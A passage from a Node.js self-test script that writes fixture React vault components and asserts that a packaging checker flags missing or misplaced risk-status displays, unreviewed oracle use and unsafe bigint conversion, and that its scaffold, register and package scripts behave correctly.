      allowedParams: ["symbol"],
      fixedParams: { feed: "qqq" },
    },
  });
  const registryOracleCheck = runVaultCheck(registryOracleSlug, { silent: true });
  assertRule("runtime registry-provisioned oracle ids block packaging", registryOracleCheck, "manual-review/oracle-usage", "blocking");
  assert.ok(
    registryOracleCheck.review?.oracles?.some((item) => item.oracleId === "reviewed-settlement-oracle" && item.endpoints?.includes("https://oracle.example.com/settlement") && item.allowedParams?.includes("symbol") && item.fixedParams?.feed === "qqq"),
    "registry oracle review output includes endpoint and param policy",
  );
  passed.push("registry oracle review output includes endpoint and param policy");

  const numberBigintSlug = `${FIXTURE_PREFIX}-number-bigint`;
  writeVault(numberBigintSlug, {
    component: `"use client";

import type { VaultComponentProps } from "@/src/sdk";
import { useFlapSdk } from "@/src/sdk";

export default function SelftestVault(_props: VaultComponentProps) {
  const { i18n } = useFlapSdk();
  const rewardAmount = 1n;
  const unsafeRewardAmount = Number(rewardAmount);
  return <div>{i18n.t("title")} {unsafeRewardAmount}</div>;
}
`,
  });
  assertRule("Number conversion for token amount math blocks packaging", runVaultCheck(numberBigintSlug, { silent: true }), "contract-abi/number-bigint", "blocking");
  process.env.FLAP_RUNTIME_ORACLE_REGISTRY = JSON.stringify({
    "reviewed-settlement-oracle": {
      endpoint: "https://oracle.example.com/settlement",
      headers: { Authorization: "Bearer example" },
      allowedParams: ["symbol"],
      fixedParams: { feed: "qqq" },
    },
  });
  const headerRegistryOracleCheck = runVaultCheck(registryOracleSlug, { silent: true });
  assertRule("runtime registry entries with headers do not provision oracle ids", headerRegistryOracleCheck, "manual-review/oracle-usage", "blocking");
  assert.ok(
    headerRegistryOracleCheck.review?.oracles?.some((item) => item.oracleId === "reviewed-settlement-oracle" && item.provisioned === false),
    "header-bearing registry oracle remains unprovisioned in review output",
  );
  if (originalOracleRegistry === undefined) {
    delete process.env.FLAP_RUNTIME_ORACLE_REGISTRY;
  } else {
    process.env.FLAP_RUNTIME_ORACLE_REGISTRY = originalOracleRegistry;
  }

  const stageGatingSlug = `${FIXTURE_PREFIX}-stage-gating`;
  writeVault(stageGatingSlug, {
    component: `"use client";

import type { VaultComponentProps } from "@/src/sdk";
import { useFlapSdk } from "@/src/sdk";

export default function SelftestVault(_props: VaultComponentProps) {
  const sdk = useFlapSdk();
  const { i18n } = sdk;
  async function submit() {
    await sdk.writeContract({
      contract: "vault",
      address: sdk.context.vaultAddress,
      abi: [],
      functionName: "submit",
    });
  }
  void submit;
  return <div>{i18n.t("title")}</div>;
}
`,
  });
  assertRule("write paths are blocked when market phase gating is missing", runVaultCheck(stageGatingSlug, { silent: true }), "manual-review/action-stage-gating", "blocking");

  const riskStatusSlug = `${FIXTURE_PREFIX}-risk-status`;
  writeVault(riskStatusSlug);
  assertRule("components must render host risk status", runVaultCheck(riskStatusSlug, { silent: true }), "risk-status/missing-host-risk-state", "blocking");

  const miniAppRiskStatusSlug = `${FIXTURE_PREFIX}-mini-app-risk-status`;
  writeVault(miniAppRiskStatusSlug, {
    component: `"use client";

import type { VaultComponentProps } from "@/src/sdk";
import { useFlapSdk } from "@/src/sdk";

export default function SelftestVault(_props: VaultComponentProps) {
  const { i18n } = useFlapSdk();
  return <div className="min-h-full">{i18n.t("title")}</div>;
}
`,
    manifest: baseManifest({
      mode: "mini-app",
      displayTitle: { zh: "自测 Mini App", en: "Selftest Mini App" },
      match: {
        bindings: [{ chainId: 56, tokenAddresses: [TOKEN_8888] }],
      },
    }),
  });
  assertNoRule("mini-app mode skips host risk status requirement", runVaultCheck(miniAppRiskStatusSlug, { silent: true }), "risk-status/missing-host-risk-state", "blocking");

  const hardcodedVisibleCopySlug = `${FIXTURE_PREFIX}-hardcoded-copy`;
  writeVault(hardcodedVisibleCopySlug, {
    component: `"use client";

import type { Address, VaultComponentProps } from "@/src/sdk";
import { readTaxVaultHostContext, useFlapSdk } from "@/src/sdk";
import { Alert, StatusBadge } from "@/src/ui";

interface Snapshot {
  collectionName: string;
}

function formatReleaseTime(value?: bigint) {
  if (!value || value <= 0n) return "-";
  const diff = Math.max(0, Number(value) * 1000 - Date.now());
  if (diff <= 0) return "现在";
  const totalSeconds = Math.floor(diff / 1000);
  const minutes = Math.floor(totalSeconds / 60);
  const seconds = totalSeconds % 60;
  if (minutes <= 0) return \`\${seconds}秒\`;
  return \`\${minutes}分\${seconds.toString().padStart(2, "0")}秒\`;
}

function makePreviewSnapshot(_contextTokenAddress: Address): Snapshot {
  return { collectionName: "凭证升级分红" };
}

export default function SelftestVault(_props: VaultComponentProps) {
  const { context, i18n } = useFlapSdk();
  const host = readTaxVaultHostContext(context.host);
  const riskLevel =
    host.vaultInfo?.riskLevel ??
    host.taxInfo?.vaultInfo?.riskLevel ??
    null;
  const riskLabel = riskLevel == null ? i18n.t("risk.missing") : String(riskLevel);
  void formatReleaseTime;
  void makePreviewSnapshot;
  return (
    <div>
      <StatusBadge tone={riskLevel === null ? "danger" : "success"}>{riskLabel}</StatusBadge>
      {riskLevel === null ? <Alert>{i18n.t("risk.missing")}</Alert> : null}
    </div>
  );
}
`,
    i18n: { en: { "risk.missing": "Risk status missing" } },
  });
  assertRule("Component.tsx hardcoded CJK visible copy is blocked", runVaultCheck(hardcodedVisibleCopySlug, { silent: true }), "i18n-policy/hardcoded-visible-copy", "blocking");

  const riskStatusSpoofSlug = `${FIXTURE_PREFIX}-risk-status-spoof`;
  writeVault(riskStatusSpoofSlug, {
    component: `"use client";

import type { VaultComponentProps } from "@/src/sdk";
import { useFlapSdk } from "@/src/sdk";
import { Alert } from "@/src/ui";

export default function SelftestVault(_props: VaultComponentProps) {
  const { context, i18n } = useFlapSdk();
  const riskLevel = 1;
  void context.host;
  return <Alert>{i18n.t("title")}</Alert>;
}
`,
  });
  assertRule("risk status check is not satisfied by loose keyword mentions", runVaultCheck(riskStatusSpoofSlug, { silent: true }), "risk-status/missing-host-risk-state", "blocking");

  const riskStatusMissingWarningSlug = `${FIXTURE_PREFIX}-risk-status-no-warning`;
  writeVault(riskStatusMissingWarningSlug, {
    component: `"use client";

import type { VaultComponentProps } from "@/src/sdk";
import { readTaxVaultHostContext, useFlapSdk } from "@/src/sdk";
import { Alert, StatusBadge } from "@/src/ui";

export default function SelftestVault(_props: VaultComponentProps) {
  const { context } = useFlapSdk();
  const host = readTaxVaultHostContext(context.host);
  const riskLevel =
    host.vaultInfo?.riskLevel ??
    host.taxInfo?.vaultInfo?.riskLevel ??
    null;
  const riskLabel = String(riskLevel ?? "unknown");
  return (
    <div>
      <StatusBadge>{riskLabel}</StatusBadge>
      <Alert>{riskLabel}</Alert>
    </div>
  );
}
`,
  });
  assertRule("risk status integration must include an explicit missing-risk warning", runVaultCheck(riskStatusMissingWarningSlug, { silent: true }), "risk-status/missing-host-risk-state", "blocking");

  const riskStatusLooseSlug = `${FIXTURE_PREFIX}-risk-status-loose`;
  writeVault(riskStatusLooseSlug, {
    component: `"use client";

import type { VaultComponentProps } from "@/src/sdk";
import { readTaxVaultHostContext, useFlapSdk } from "@/src/sdk";
import { Alert, StatusBadge } from "@/src/ui";

export default function SelftestVault(_props: VaultComponentProps) {
  const { context, i18n } = useFlapSdk();
  const host = readTaxVaultHostContext(context.host);
  const riskLevel =
    host.vaultInfo?.riskLevel ??
    host.taxInfo?.vaultInfo?.riskLevel ??
    null;
  const isRiskUnknown = riskLevel == null;
  const riskLabel = isRiskUnknown ? i18n.t("title") : String(riskLevel);
  return (
    <div>
      <StatusBadge>{riskLabel}</StatusBadge>
      {isRiskUnknown && <Alert>{i18n.t("title")}</Alert>}
    </div>
  );
}
`,
  });
  assertNoRule("risk status integration accepts multiline risk derivation and boolean missing-risk guards", runVaultCheck(riskStatusLooseSlug, { silent: true }), "risk-status/missing-host-risk-state", "blocking");

  const manualLowRiskSlug = `${FIXTURE_PREFIX}-manual-low-risk`;
  writeVault(manualLowRiskSlug, {
    component: `"use client";

import type { VaultComponentProps } from "@/src/sdk";
import { readTaxVaultHostContext, useFlapSdk } from "@/src/sdk";
import { Alert, StatusBadge } from "@/src/ui";

export default function SelftestVault(_props: VaultComponentProps) {
  const { context, i18n } = useFlapSdk();
  const host = readTaxVaultHostContext(context.host);
  const riskLevel =
    host.vaultInfo?.riskLevel ??
    host.taxInfo?.vaultInfo?.riskLevel ??
    null;
  const riskLabel = riskLevel == null ? i18n.t("risk.missing") : String(riskLevel);
  return (
    <div>
      <StatusBadge>{riskLabel}</StatusBadge>
      {riskLevel === null ? <Alert>{i18n.t("risk.missing")}</Alert> : null}
      <StatusBadge>{i18n.t("risk.low")}</StatusBadge>
    </div>
  );
}
`,
    i18n: { en: { "risk.low": "Low risk", "risk.missing": "Risk status missing" } },
  });
  assertRule("manual low-risk labels are blocked even when host risk status is wired", runVaultCheck(manualLowRiskSlug, { silent: true }), "risk-status/manual-low-risk-label", "blocking");

  const hostDerivedLowRiskSlug = `${FIXTURE_PREFIX}-host-derived-low-risk`;
  writeVault(hostDerivedLowRiskSlug, {
    component: `"use client";

import type { VaultComponentProps } from "@/src/sdk";
import { readTaxVaultHostContext, useFlapSdk } from "@/src/sdk";
import { Alert, StatusBadge } from "@/src/ui";

export default function SelftestVault(_props: VaultComponentProps) {
  const { context, i18n } = useFlapSdk();
  const host = readTaxVaultHostContext(context.host);
  const riskLevel =
    host.vaultInfo?.riskLevel ??
    host.taxInfo?.vaultInfo?.riskLevel ??
    null;
  const riskLabel =
    riskLevel === 1
      ? i18n.t("risk.low")
      : riskLevel == null
        ? i18n.t("risk.missing")
        : String(riskLevel);
  return (
    <div>
      <StatusBadge>{riskLabel}</StatusBadge>
      {riskLevel === null ? <Alert>{i18n.t("risk.missing")}</Alert> : null}
    </div>
  );
}
`,
    i18n: { en: { "risk.low": "Low risk", "risk.missing": "Risk status missing" } },
  });
  assertNoRule("host-derived low-risk label is accepted", runVaultCheck(hostDerivedLowRiskSlug, { silent: true }), "risk-status/manual-low-risk-label", "blocking");

  const lateRiskStatusSlug = `${FIXTURE_PREFIX}-late-risk-status`;
  const lateRiskStatusFiller = Array.from({ length: 36 }, (_, index) => `      <div data-row="${index}">{i18n.t("risk.missing")}</div>`).join("\n");
  writeVault(lateRiskStatusSlug, {
    component: `"use client";

import type { VaultComponentProps } from "@/src/sdk";
import { readTaxVaultHostContext, useFlapSdk } from "@/src/sdk";
import { Alert, StatusBadge } from "@/src/ui";

export default function SelftestVault(_props: VaultComponentProps) {
  const { context, i18n } = useFlapSdk();
  const host = readTaxVaultHostContext(context.host);
  const riskLevel =
    host.vaultInfo?.riskLevel ??
    host.taxInfo?.vaultInfo?.riskLevel ??
    null;
  const riskLabel = riskLevel == null ? i18n.t("risk.missing") : String(riskLevel);
  return (
    <div>
${lateRiskStatusFiller}
      <StatusBadge>{riskLabel}</StatusBadge>
      {riskLevel === null ? <Alert>{i18n.t("risk.missing")}</Alert> : null}
    </div>
  );
}
`,
    i18n: { en: { "risk.missing": "Risk status missing" } },
  });
  assertRule("risk status must stay within the first three business UI rows", runVaultCheck(lateRiskStatusSlug, { silent: true }), "risk-status/not-prominent-placement", "blocking");

  const riskAfterPreviewSlug = `${FIXTURE_PREFIX}-risk-after-preview`;
  writeVault(riskAfterPreviewSlug, {
    component: `"use client";

import type { VaultComponentProps } from "@/src/sdk";
import { readTaxVaultHostContext, useFlapSdk } from "@/src/sdk";
import { Alert, StatusBadge } from "@/src/ui";

function ButterflyCardPreview() {
  return <div>{null}</div>;
}

export default function SelftestVault(_props: VaultComponentProps) {
  const { context, i18n } = useFlapSdk();
  const host = readTaxVaultHostContext(context.host);
  const riskLevel =
    host.vaultInfo?.riskLevel ??
    host.taxInfo?.vaultInfo?.riskLevel ??
    null;
  const riskLabel = riskLevel == null ? i18n.t("risk.missing") : String(riskLevel);
  return (
    <div>
      <ButterflyCardPreview />
      <StatusBadge tone={riskLevel === null ? "danger" : "success"}>{riskLabel}</StatusBadge>
      {riskLevel === null ? <Alert>{i18n.t("risk.missing")}</Alert> : null}
    </div>
  );
}
`,
    i18n: { en: { "risk.missing": "Risk status missing" } },
  });
  assertRule("risk status cannot be preceded by a preview or hero block", runVaultCheck(riskAfterPreviewSlug, { silent: true }), "risk-status/not-prominent-placement", "blocking");

  for (const beforeRisk of [false, true]) {
    const videoSlug = `${FIXTURE_PREFIX}-video-${beforeRisk ? "before" : "after"}`;
    const player = '<VideoSessionPlayer clips={[]} label={i18n.t("video.label")} fallback={<p>{i18n.t("video.unavailable")}</p>} />';
    const risk = '<StatusBadge>{riskLabel}</StatusBadge>{riskLevel === null ? <Alert>{i18n.t("risk.missing")}</Alert> : null}';
    writeVault(videoSlug, {
      component: componentWithRiskBody(`  return <div>${beforeRisk ? player + risk : risk + player}</div>;`)
        .replace('import { Alert, StatusBadge }', 'import { Alert, StatusBadge, VideoSessionPlayer }'),
      i18n: { en: { "risk.missing": "Risk status missing", "video.label": "Video session", "video.unavailable": "Video unavailable" } },
    });
    const result = runVaultCheck(videoSlug, { silent: true });
    if (beforeRisk) assertRule("video session cannot precede contract risk", result, "risk-status/not-prominent-placement", "blocking");
    else assertNoRule("video session after contract risk is accepted", result, "risk-status/not-prominent-placement", "blocking");
    assertNoRule("controlled video session does not need arbitrary media permission", result, "media-policy/remote-media", "blocking");
  }

  const riskAfterCanvasSlug = `${FIXTURE_PREFIX}-risk-after-canvas`;
  writeVault(riskAfterCanvasSlug, {
    component: `"use client";

import type { VaultComponentProps } from "@/src/sdk";
import { readTaxVaultHostContext, useFlapSdk } from "@/src/sdk";
import { Alert, StatusBadge } from "@/src/ui";

export default function SelftestVault(_props: VaultComponentProps) {
  const { context, i18n } = useFlapSdk();
  const host = readTaxVaultHostContext(context.host);
  const riskLevel =
    host.vaultInfo?.riskLevel ??
    host.taxInfo?.vaultInfo?.riskLevel ??
    null;
  const riskLabel = riskLevel == null ? i18n.t("risk.missing") : String(riskLevel);
  return (
    <div>
      <canvas width={320} height={160} />
      <StatusBadge tone={riskLevel === null ? "danger" : "success"}>{riskLabel}</StatusBadge>
      {riskLevel === null ? <Alert>{i18n.t("risk.missing")}</Alert> : null}
    </div>
  );
}
`,
    i18n: { en: { "risk.missing": "Risk status missing" } },
  });
  assertRule("risk status cannot be preceded by a canvas visual", runVaultCheck(riskAfterCanvasSlug, { silent: true }), "risk-status/not-prominent-placement", "blocking");

  const riskBeforeCanvasSlug = `${FIXTURE_PREFIX}-risk-before-canvas`;
  writeVault(riskBeforeCanvasSlug, {
    component: `"use client";

import type { VaultComponentProps } from "@/src/sdk";
import { readTaxVaultHostContext, useFlapSdk } from "@/src/sdk";
import { Alert, StatusBadge } from "@/src/ui";

export default function SelftestVault(_props: VaultComponentProps) {
  const { context, i18n } = useFlapSdk();
  const host = readTaxVaultHostContext(context.host);
  const riskLevel =
    host.vaultInfo?.riskLevel ??
    host.taxInfo?.vaultInfo?.riskLevel ??
    null;
  const riskLabel = riskLevel == null ? i18n.t("risk.missing") : String(riskLevel);
  return (
    <div>
      <StatusBadge tone={riskLevel === null ? "danger" : "success"}>{riskLabel}</StatusBadge>
      {riskLevel === null ? <Alert>{i18n.t("risk.missing")}</Alert> : null}
      <canvas width={320} height={160} />
    </div>
  );
}
`,
    i18n: { en: { "risk.missing": "Risk status missing" } },
  });
  assertNoRule("risk status before a canvas visual is accepted", runVaultCheck(riskBeforeCanvasSlug, { silent: true }), "risk-status/not-prominent-placement", "blocking");

  const riskAfterThreeRowsSlug = `${FIXTURE_PREFIX}-risk-after-three-rows`;
  writeVault(riskAfterThreeRowsSlug, {
    component: `"use client";

import type { VaultComponentProps } from "@/src/sdk";
import { readTaxVaultHostContext, useFlapSdk } from "@/src/sdk";
import { Alert, DetailTile, Metric, StatusBadge } from "@/src/ui";

export default function SelftestVault(_props: VaultComponentProps) {
  const { context, i18n } = useFlapSdk();
  const host = readTaxVaultHostContext(context.host);
  const riskLevel =
    host.vaultInfo?.riskLevel ??
    host.taxInfo?.vaultInfo?.riskLevel ??
    null;
  const riskLabel = riskLevel == null ? i18n.t("risk.missing") : String(riskLevel);
  return (
    <div>
      <StatusBadge>{i18n.t("state.ready")}</StatusBadge>
      <DetailTile label={i18n.t("labels.balance")} value="0" />
      <Metric label={i18n.t("labels.claimable")} value="0" />
      <StatusBadge tone={riskLevel === null ? "danger" : "success"}>{riskLabel}</StatusBadge>
      {riskLevel === null ? <Alert>{i18n.t("risk.missing")}</Alert> : null}
    </div>
  );
}
`,
    i18n: { en: { "labels.balance": "Balance", "labels.claimable": "Claimable", "risk.missing": "Risk status missing", "state.ready": "Ready" } },
  });
  assertRule("risk status cannot appear after the first three business UI rows", runVaultCheck(riskAfterThreeRowsSlug, { silent: true }), "risk-status/not-prominent-placement", "blocking");

  const riskThirdRowSlug = `${FIXTURE_PREFIX}-risk-third-row`;
  writeVault(riskThirdRowSlug, {
    component: `"use client";

import type { VaultComponentProps } from "@/src/sdk";
import { readTaxVaultHostContext, useFlapSdk } from "@/src/sdk";
import { Alert, DetailTile, StatusBadge } from "@/src/ui";

export default function SelftestVault(_props: VaultComponentProps) {
  const { context, i18n } = useFlapSdk();
  const host = readTaxVaultHostContext(context.host);
  const riskLevel =
    host.vaultInfo?.riskLevel ??
    host.taxInfo?.vaultInfo?.riskLevel ??
    null;
  const riskLabel = riskLevel == null ? i18n.t("risk.missing") : String(riskLevel);
  return (
    <div>
      <StatusBadge>{i18n.t("state.ready")}</StatusBadge>
      <DetailTile label={i18n.t("labels.balance")} value="0" />
      <StatusBadge tone={riskLevel === null ? "danger" : "success"}>{riskLabel}</StatusBadge>
      {riskLevel === null ? <Alert>{i18n.t("risk.missing")}</Alert> : null}
    </div>
  );
}
`,
    i18n: { en: { "labels.balance": "Balance", "risk.missing": "Risk status missing", "state.ready": "Ready" } },
  });
  assertNoRule("risk status in the third business UI row is accepted", runVaultCheck(riskThirdRowSlug, { silent: true }), "risk-status/not-prominent-placement", "blocking");

  execFileSync(process.execPath, ["scripts/vault-e2e.mjs"], {
    cwd: ROOT,
    env: { ...process.env, VAULT_E2E_CONSOLE_FILTER_SELFTEST: "1" },
    stdio: "pipe",
  });
  passed.push("vault:e2e console filter ignores transient network-changed resource errors only");

  const rowHeavyDashboardSlug = `${FIXTURE_PREFIX}-row-heavy-dashboard`;
  writeVault(rowHeavyDashboardSlug, {
    component: `"use client";

import type { VaultComponentProps } from "@/src/sdk";
import { readTaxVaultHostContext, useFlapSdk } from "@/src/sdk";
import { Alert, Button, Card, CardContent, CardHeader, CardTitle, DetailTile, Metric, StatusBadge } from "@/src/ui";

export default function SelftestVault(_props: VaultComponentProps) {
  const { context, i18n } = useFlapSdk();
  const host = readTaxVaultHostContext(context.host);
  const riskLevel =
    host.vaultInfo?.riskLevel ??
    host.taxInfo?.vaultInfo?.riskLevel ??
    null;
  const riskLabel = riskLevel == null ? i18n.t("risk.missing") : String(riskLevel);
  return (
    <div>
      <Card>
        <CardHeader>
          <CardTitle>{i18n.t("title")}</CardTitle>
          <StatusBadge tone={riskLevel === null ? "danger" : "success"}>{riskLabel}</StatusBadge>
        </CardHeader>
        <CardContent>
          {riskLevel === null ? <Alert>{i18n.t("risk.missing")}</Alert> : null}
          <Metric label={i18n.t("labels.a")} value="1" />
          <Metric label={i18n.t("labels.b")} value="2" />
          <Metric label={i18n.t("labels.c")} value="3" />
        </CardContent>
      </Card>
      <Card>
        <CardContent>
          <DetailTile label={i18n.t("labels.d")} value="4" />
          <DetailTile label={i18n.t("labels.e")} value="5" />
          <DetailTile label={i18n.t("labels.f")} value="6" />
        </CardContent>
      </Card>
      <Card>
        <CardContent>
          <DetailTile label={i18n.t("labels.g")} value="7" />
          <DetailTile label={i18n.t("labels.h")} value="8" />
          <Button>{i18n.t("actions.submit")}</Button>
        </CardContent>
      </Card>
    </div>
  );
}
`,
    i18n: {
      en: {
        "actions.submit": "Submit",
        "labels.a": "A",
        "labels.b": "B",
        "labels.c": "C",
        "labels.d": "D",
        "labels.e": "E",
        "labels.f": "F",
        "labels.g": "G",
        "labels.h": "H",
        "risk.missing": "Risk status missing",
        title: "Selftest",
      },
    },
  });
  assertRule("row-heavy dashboard layouts are blocked for new Vault UI", runVaultCheck(rowHeavyDashboardSlug, { silent: true }), "visual-policy/row-heavy-dashboard", "blocking");

  const scaffoldFlowSlug = `${FIXTURE_PREFIX}-flow`;
  assert.throws(() =>
    execFileSync(process.execPath, ["scripts/vault-scaffold.mjs", `${FIXTURE_PREFIX}-zero-scaffold`, "--chain", "56", "--factory", ZERO_ADDRESS, "--token", TOKEN, "--locales", "en"], {
      cwd: ROOT,
      stdio: "pipe",
    }),
  );
  passed.push("scaffold rejects zero factory input");

  assert.throws(() =>
    execFileSync(process.execPath, ["scripts/vault-scaffold.mjs", `${FIXTURE_PREFIX}-placeholder-scaffold`, "--chain", "56", "--factory", PLACEHOLDER_FACTORY, "--token", TOKEN, "--locales", "en"], {
      cwd: ROOT,
      stdio: "pipe",
    }),
  );
  passed.push("scaffold rejects template placeholder factory input");

  assert.throws(() =>
    execFileSync(process.execPath, ["scripts/vault-scaffold.mjs", `${FIXTURE_PREFIX}-placeholder-token-scaffold`, "--chain", "56", "--factory", FACTORY, "--token", PLACEHOLDER_TOKEN, "--locales", "en"], {
      cwd: ROOT,
      stdio: "pipe",
    }),
  );
  passed.push("scaffold rejects template placeholder token input");

  assert.throws(() =>
    execFileSync(process.execPath, ["scripts/vault-scaffold.mjs", `${FIXTURE_PREFIX}-non-allowed-suffix-token-scaffold`, "--chain", "56", "--factory", FACTORY, "--token", NON_7777_TOKEN, "--locales", "en"], {
      cwd: ROOT,
      stdio: "pipe",
    }),
  );
  passed.push("scaffold rejects non-7777/8888 test token input");

  assert.throws(() =>
    execFileSync(process.execPath, ["scripts/vault-scaffold.mjs", `${FIXTURE_PREFIX}-invalid-erc20-token-scaffold`, "--chain", "56", "--factory", FACTORY, "--token", NON_ERC20_TOKEN, "--locales", "en"], {
      cwd: ROOT,
      stdio: "pipe",
    }),
  );
  passed.push("scaffold rejects undeployed ERC20 token input");

  const defaultMiniAppTokenScaffoldSlug = `${FIXTURE_PREFIX}-default-mini-app-token`;
  createdFolderNames.push(defaultMiniAppTokenScaffoldSlug);
  execFileSync(
    process.execPath,
    ["scripts/vault-scaffold.mjs", defaultMiniAppTokenScaffoldSlug, "--chain", "56", "--capability", "three-r3f-v1", "--locales", "en"],
    { cwd: ROOT, stdio: "pipe" },
  );
  const defaultMiniAppManifest = JSON.parse(fs.readFileSync(path.join(ROOT, "src", "vaults", defaultMiniAppTokenScaffoldSlug, "manifest.json"), "utf8"));
  assert.equal(defaultMiniAppManifest.match.bindings[0].tokenAddresses[0], STANDARD_MINI_APP_PREVIEW_TOKEN);
  passed.push("Mini App scaffold defaults to the deployed standard preview token when --token is omitted");

  const partialTokenScaffoldSlug = `${FIXTURE_PREFIX}-partial-token-scaffold`;
  createdFolderNames.push(partialTokenScaffoldSlug);
  execFileSync(
    process.execPath,
    [
      "scripts/vault-scaffold.mjs",
      partialTokenScaffoldSlug,
      "--chain",
      "56",
      "--factory",
      FACTORY,
      "--token",
      TOKEN,
      "--chain",
      "97",
      "--factory",
      FACTORY,
      "--locales",
      "en",
    ],
    {
      cwd: ROOT,
      stdio: "pipe",
    },
  );
  passed.push("scaffold accepts one manifest test token for multiple bindings");

  const threeScaffold = JSON.parse(
    execFileSync(
      process.execPath,
      [
        "scripts/vault-scaffold.mjs",
        `${FIXTURE_PREFIX}-three-scaffold`,
        "--capability",
        "three-r3f-v1",
        "--chain",
        "56",
        "--token",
        "0x9adc2f9dbc4578808f0cdb30d51b5199ff4b8888",
        "--display-title-zh",
        "三维自测",
        "--display-title-en",
        "3D Selftest",
        "--dry-run",
      ],
      { cwd: ROOT, encoding: "utf8" },
    ),
  );
  assert.equal(threeScaffold.ok, true);
  assert.equal(threeScaffold.dryRun, true);
  passed.push("scaffold supports token-scoped three-r3f-v1 Mini Apps");

  const taxTokenMiniAppScaffold = JSON.parse(
    execFileSync(
      process.execPath,
      [
        "scripts/vault-scaffold.mjs",
        `${FIXTURE_PREFIX}-tax-mini-scaffold`,
        "--mode",
        "mini-app",
        "--capability",
        "three-r3f-v1",
        "--chain",
        "56",
        "--token",
        TOKEN,
        "--dry-run",
      ],
      { cwd: ROOT, encoding: "utf8" },
    ),
  );
  assert.equal(taxTokenMiniAppScaffold.ok, true);
  passed.push("scaffold supports explicit token-scoped 7777 Tax Token Mini Apps");

  const vaultThreeScaffoldSlug = `${FIXTURE_PREFIX}-vault-three-scaffold`;
  createdFolderNames.push(vaultThreeScaffoldSlug);
  execFileSync(
    process.execPath,
    [
      "scripts/vault-scaffold.mjs",
      vaultThreeScaffoldSlug,
      "--capability",
      "three-r3f-v1",
      "--chain",
      "56",
      "--factory",
      FACTORY,
      "--token",
      SECOND_TOKEN,
      "--locales",
      "en",
    ],
    { cwd: ROOT, stdio: "pipe" },
  );
  const vaultThreeManifest = JSON.parse(fs.readFileSync(path.join(ROOT, "src", "vaults", vaultThreeScaffoldSlug, "manifest.json"), "utf8"));
  const vaultThreeComponent = fs.readFileSync(path.join(ROOT, "src", "vaults", vaultThreeScaffoldSlug, "Component.tsx"), "utf8");
  assert.equal(vaultThreeManifest.mode, undefined);
  assert.equal(vaultThreeManifest.displayTitle, undefined);
  assert.equal(vaultThreeManifest.match.bindings[0].factoryAddress, FACTORY);
  assert.ok(vaultThreeComponent.includes("readTaxVaultHostContext"));
  assertRule("scaffolded 7777 three-r3f-v1 Vault UI passes checker", runVaultCheck(vaultThreeScaffoldSlug, { silent: true }), "manual-review/vault-ui-3d", "warning");
  passed.push("scaffold supports factory-scoped 7777 three-r3f-v1 Vault UI without Mini App fields");

  const crlfRegisterSlug = `${FIXTURE_PREFIX}-crlf-register`;
  writeVault(crlfRegisterSlug);
  fs.writeFileSync(INDEX_PATH, fs.readFileSync(INDEX_PATH, "utf8").replace(/\r?\n/g, "\r\n"));
  const crlfRegisterOutput = execFileSync(process.execPath, ["scripts/vault-register.mjs", crlfRegisterSlug], {
    cwd: ROOT,
    encoding: "utf8",
    stdio: "pipe",
  });
  const crlfRegisterReport = JSON.parse(crlfRegisterOutput);
  assert.equal(crlfRegisterReport.ok, true);
  assert.ok(fs.readFileSync(INDEX_PATH, "utf8").includes(`\r\n  "${crlfRegisterSlug}": {`));
  const crlfUnregisterOutput = execFileSync(process.execPath, ["scripts/vault-register.mjs", crlfRegisterSlug, "--remove"], {
    cwd: ROOT,
    encoding: "utf8",
    stdio: "pipe",
  });
  const crlfUnregisterReport = JSON.parse(crlfUnregisterOutput);
  assert.equal(crlfUnregisterReport.ok, true);
  assert.equal(crlfUnregisterReport.removed, true);
  assert.equal(fs.readFileSync(INDEX_PATH, "utf8").includes(`./${crlfRegisterSlug}/Component`), false);
  passed.push("vault:register supports CRLF index.ts files");

  createdFolderNames.push(scaffoldFlowSlug);
  createdPackagePaths.push(path.join(ROOT, "dist", `${scaffoldFlowSlug}.zip`));
  execFileSync(process.execPath, ["scripts/vault-scaffold.mjs", scaffoldFlowSlug, "--chain", "56", "--factory", FACTORY, "--token", TOKEN, "--locales", "en,zh"], {
    cwd: ROOT,
    stdio: "pipe",
  });
  assert.ok(fs.readFileSync(INDEX_PATH, "utf8").includes(`\n  "${scaffoldFlowSlug}": {`));
  passed.push("scaffold registration keeps each module entry on its own line");

  const scaffoldCheck = runVaultCheck(scaffoldFlowSlug, { silent: true });
  assert.equal(scaffoldCheck.summary.blocking, 0);
  passed.push("scaffolded package passes vault:check");

  writePassingE2EReport(scaffoldFlowSlug);
  passed.push("scaffolded package has a current E2E proof before packaging");

  const packageOutput = execFileSync(process.execPath, ["scripts/vault-package.mjs", scaffoldFlowSlug], {
    cwd: ROOT,
    encoding: "utf8",
    stdio: "pipe",
  });
  const packageReport = JSON.parse(packageOutput);
  assert.equal(packageReport.ok, true);
  assert.equal(packageReport.folderName, scaffoldFlowSlug);
  passed.push("scaffolded package can be packaged");

  const verifyOutput = execFileSync(process.execPath, ["scripts/vault-verify-package.mjs", packageReport.sourcePackagePath], {
    cwd: ROOT,
    encoding: "utf8",
    stdio: "pipe",
  });
  const verifyReport = JSON.parse(verifyOutput);
  assert.equal(verifyReport.ok, true);
  assert.equal(verifyReport.folderName, scaffoldFlowSlug);
  passed.push("scaffolded package verifies marker, file list, metadata, and hashes");

  const unregisterOutput = execFileSync(process.execPath, ["scripts/vault-register.mjs", scaffoldFlowSlug, "--remove"], {
    cwd: ROOT,
    encoding: "utf8",
    stdio: "pipe",
  });
  const unregisterReport = JSON.parse(unregisterOutput);
  assert.equal(unregisterReport.ok, true);
  assert.equal(unregisterReport.removed, true);
  assert.equal(fs.readFileSync(INDEX_PATH, "utf8").includes(`./${scaffoldFlowSlug}/Component`), false);
  passed.push("vault:register --remove deregisters local preview wiring");

  console.log(JSON.stringify({ ok: true, tests: passed }, null, 2));
} finally {
  try {
    fs.writeFileSync(INDEX_PATH, originalIndex);
  } catch {
    // Ignore cleanup errors in restricted environments.
  }
  for (const folderName of createdFolderNames) {
    try {
      fs.rmSync(path.join(ROOT, "src", "vaults", folderName), { recursive: true, force: true });
      fs.rmSync(path.join(ROOT, E2E_DIST_DIR, folderName), { recursive: true, force: true });
    } catch {
      // Ignore cleanup errors in restricted environments.
    }
  }
  for (const packagePath of createdPackagePaths) {
    try {
      fs.rmSync(packagePath, { force: true });
    } catch {
      // Ignore cleanup errors in restricted environments.
    }
  }
}
